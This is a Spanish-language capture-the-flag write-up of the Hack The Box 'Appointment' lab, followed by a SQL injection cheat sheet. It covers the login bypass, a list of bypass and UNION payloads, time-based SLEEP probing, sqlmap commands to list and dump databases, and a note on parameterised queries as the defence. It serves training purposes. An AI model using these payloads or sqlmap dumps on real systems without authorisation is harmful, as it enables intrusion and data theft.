# Appointment — HTB Starting Point (Tier 1)

**SO:** Linux · **Dificultad:** Very Easy · **Tema:** SQL Injection

## Resumen
Formulario de login vulnerable a **inyección SQL**. Se usa un comentario de MySQL para saltarse la comprobación de contraseña y entrar como admin.

## Pasos

**1. Escaneo**
```bash
nmap -sV -Pn <IP>
```
Puerto **80** (HTTP, Apache) abierto.

**2. Enumeración web**
Se encuentra un formulario de login en la web.

**3. Inyección SQL (bypass de login)**
En el formulario:
- **Usuario:** `admin'#`
- **Contraseña:** cualquiera

**Por qué funciona:** la consulta interna es algo como:
```sql
SELECT * FROM users WHERE username='admin' AND password='...'
```
El `'` cierra el nombre y el `#` comenta el resto (la parte de la contraseña):
```sql
SELECT * FROM users WHERE username='admin'
```
→ entras sin saber la contraseña.

**4. Flag**
Tras el bypass, la flag aparece en la página ("Congratulations...").

## Lección
Entrada de usuario sin sanitizar → inyección SQL. El `#` (comentario de una línea en MySQL) anula el resto de la consulta.

**OWASP:** A03:2021 – Injection

---

## Extra: inyección SQL (kit completo del tema)

**Detección:** meter `'` o `"` en un campo y ver si da error SQL → posible inyección.

**Comentarios en MySQL** (para anular el resto de la consulta):
- `#`
- `-- ` (doble guion + espacio)
- `/* */`

**Payloads de bypass de login:**
```
admin'#
admin'-- -
' OR 1=1-- -
' OR '1'='1
```
(`OR 1=1` hace la condición siempre verdadera.)

**Tipos de inyección SQL:**
- **In-band** → el resultado se ve en la misma página:
  - **UNION-based** → `' UNION SELECT 1,2,3-- -` para extraer datos de otras tablas.
  - **Error-based** → sacas datos a través de los mensajes de error.
- **Blind (a ciegas)** → no ves el resultado directo:
  - **Boolean** → la página cambia según verdadero/falso.
  - **Time-based** → usas `SLEEP(5)` y mides si tarda.

**Automatización:**
```bash
sqlmap -u "http://<IP>/pagina?id=1" --dbs        # detectar y listar bases de datos
sqlmap -r peticion.txt --dump                    # volcar datos (petición guardada de Burp)
```

**Defensa:** **consultas parametrizadas / prepared statements** (nunca concatenar la entrada del usuario en la query) + validación de entrada.
